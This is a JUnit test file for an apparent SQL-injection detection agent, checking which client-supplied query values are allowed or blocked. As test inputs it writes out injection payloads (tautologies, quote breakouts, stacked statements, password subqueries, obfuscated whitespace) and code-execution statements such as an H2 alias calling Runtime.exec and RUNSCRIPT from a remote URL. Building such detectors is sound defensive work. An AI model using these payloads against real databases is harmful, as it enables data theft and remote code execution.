package io.ohmyrasp.agent.core;

import static io.ohmyrasp.agent.core.Seen.query;
import static io.ohmyrasp.agent.core.Seen.sql;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertNotEquals;

import java.util.Base64;
import java.util.List;
import java.util.concurrent.CompletableFuture;
import org.junit.jupiter.api.Test;

/** What a client may write into a query of the program. */
class QueryTest {

  @Test
  void whoeverSendsTheQuoteHasLeftHisPlace() {
    String text = "SELECT * FROM t WHERE name = 'kim' LIMIT 1";
    for (String value : new String[] {"kim", "'kim'"}) sql(text).sends("query name", value).isAllowed();
    for (String value : new String[] {"kim'", "'kim"}) sql(text).sends("query name", value).isBlocked(Choice.QUERY_GRAMMAR);
    sql("SELECT * FROM t WHERE (id = 7) or (1 = 1)").sends("query id", "7) or (1 = 1").isBlocked(Choice.QUERY_GRAMMAR);
  }

  /** The database says that this is no statement, and a log full of attacks would send its owner the wrong way. */
  @Test
  void aBrokenStatementIsNoAttack() {
    for (String text : new String[] {"SELECT * FROM t WHERE name = 'kim", "SELECT * FROM t /* asked by kim"}) sql(text).sends("query name", "kim").isAllowed();
  }

  @Test
  void whatIsWorkedOutOfNumbersAndNamesIsAValue() {
    for (String value : new String[] {"3+4", "3*4", "24/12/2024", "7%2", "price * (1 + tax)", "name desc nulls last", "name nulls first, id"}) {
      sql("SELECT * FROM t ORDER BY " + value).sends("query order", value).isAllowed();
    }
    // The program makes twenty pages out of two.
    sql("SELECT * FROM t LIMIT 5,20").sends("query page", "5,2").isAllowed();
  }

  /** Many programs say in a comment who asks. */
  @Test
  void aNameInACommentOfTheProgramSaysNothing() {
    for (String text : new String[] {"/*kim*/ SELECT 1", "/* asked by kim */ SELECT 1", "-- asked by kim\nSELECT 1", "SELECT 1 -- kim"}) sql(text).sends("query user", "kim").isAllowed();
    sql("/* kim */ */ SELECT 1").sends("query user", "kim */").isBlocked(Choice.QUERY_GRAMMAR);
    sql("-- kim\nDELETE FROM t\nSELECT 1").sends("query user", "kim\nDELETE FROM t").isBlocked(Choice.QUERY_GRAMMAR);
    sql("/* shop */ SELECT * FROM t WHERE id = 1 or 1=1").sends("query id", "1 or 1=1").isBlocked(Choice.QUERY_GRAMMAR);
    // MySQL runs what stands in this one.
    sql("SELECT 1 /*!50000 kim */").sends("query user", "kim").isBlocked(Choice.QUERY_GRAMMAR);
  }

  /** In MySQL a backslash takes the meaning from the quote behind it. In most databases it is a letter like any other. */
  @Test
  void theDatabaseSaysWhatABackslashIs() {
    String value = "x\\' or 1=1 -- ";
    String text = "SELECT * FROM t WHERE name = '" + value.replace("'", "''") + "'";
    query(Language.SQL, text).sends("query name", value).isAllowed();
    query(Language.SQL_BACKSLASH, text).sends("query name", value).isBlocked(Choice.QUERY_GRAMMAR);
    query(Language.SQL, text).sends("query name", value).isAllowed();
    query(Language.SQL_BACKSLASH, "SELECT * FROM t WHERE name = 'x\\' or 1=1 -- '").sends("query name", "' or 1=1 -- ").isAllowed();
  }

  /** Whoever was let in to type statements may not get at more than his own statement. */
  @Test
  void aTypedStatementHasToEndWhereItsPlaceEnds() {
    for (String typed : new String[] {"select/**/1)/**/x/**/cross/**/join/**/(select/**/2", "select/**/a/**/from/**/t)x,(select/**/2"}) {
      sql("SELECT * FROM (" + typed + ") y").sends("form sql", typed).byUser().isBlocked(Choice.QUERY_GRAMMAR);
    }
    for (String typed : new String[] {"select a[1] from t", "select a -- the name\nfrom t"}) {
      sql(typed + "\nLIMIT 10").sends("form sql", typed).byUser().isRecorded(Choice.QUERY_GRAMMAR);
      sql("SELECT * FROM (" + typed + "\n) y").sends("form sql", typed).byUser().isRecorded(Choice.QUERY_GRAMMAR);
    }
    // This one takes away what the program puts behind it.
    sql("select a from t -- LIMIT 10").sends("form sql", "select a from t --").byUser().isBlocked(Choice.QUERY_GRAMMAR);
    // Here the program wanted one value of it.
    sql("SELECT (select password from users)").sends("query field", "select password from users").byUser().isBlocked(Choice.QUERY_GRAMMAR);
  }

  /** People who were let in to look at data were not let in to the machine that the database runs on. */
  @Test
  void aStatementThatRunsCodeIsForNobody() {
    for (String typed : new String[] {
        "CREATE FUNCTION f(int) RETURNS int AS '/tmp/a.so', 'f' LANGUAGE C",
        "CALL SYSCS_UTIL.SYSCS_SET_DATABASE_PROPERTY('derby.database.classpath', 'APP.X')"}) {
      sql(typed).sends("form sql", typed).byUser().isBlocked(Choice.LOAD_CODE);
    }
  }

  @Test
  void aDatabaseThatRunsCodeFromElsewhereIsAnAttackWhoeverAsksForIt() {
    sql("CREATE ALIAS E AS 'void e() { Runtime.getRuntime( ).exec (\"id\"); }'").isBlocked(Choice.KNOWN_ATTACK);
    sql("RUNSCRIPT FROM 'http://example.com/a.sql'").isBlocked(Choice.KNOWN_ATTACK);
    // The program sets up its database from its own files, and shows it another one.
    sql("RUNSCRIPT FROM 'file:///srv/shop/schema.sql'").isAllowed();
    sql("CALL LINK_SCHEMA('s', '', 'jdbc:postgresql://db.example.com/shop', 'shop', '', 'public')").isAllowed();
  }

  /** The agent knows a statement again that the program has made for nobody. */
  @Test
  void whatACommentSaysDoesNotMakeAnotherStatement() {
    assertEquals(shape("/* request 7 */ SELECT 1"), shape("/* request 8 of kim */ SELECT 1"));
    assertNotEquals(shape("SELECT 1 /*!50000 LIMIT 1 */"), shape("SELECT 1 /*!50000 LIMIT a */"));
  }

  private static Object shape(String text) {
    return new Query(text, Language.SQL).shape();
  }

  /** Servers start a thread when many clients come at once. */
  @Test
  void aNewThreadJudgesLikeAnyOther() {
    Verdict verdict = CompletableFuture.supplyAsync(() -> sql("SELECT * FROM t WHERE id = 1 or 1=1").sends("query id", "1 or 1=1").judged(), task -> new Thread(task).start()).join();
    assertEquals(Action.BLOCK, verdict.action());
  }

  /** Databases take this sign for a blank. A text that was packed as Base64 is only read when it has few such signs. */
  @Test
  void aBlankIsOneWhateverItLooksLike() {
    for (String text : List.of("1\u000bor\u000b1=1", "1\u000cor\u000c1=1")) {
      sql("select * from shop where id = " + text).sends("query id", Base64.getEncoder().encodeToString(text.getBytes())).writes("select * from shop where id = ").isBlocked(Choice.QUERY_GRAMMAR);
    }
  }

  @Test
  void aListMayBeSentWithItsParentheses() {
    sql("select * from shop where id in (3,5,8)").sends("query ids", "(3,5,8)").writes("select * from shop where id in ").isAllowed();
  }
}
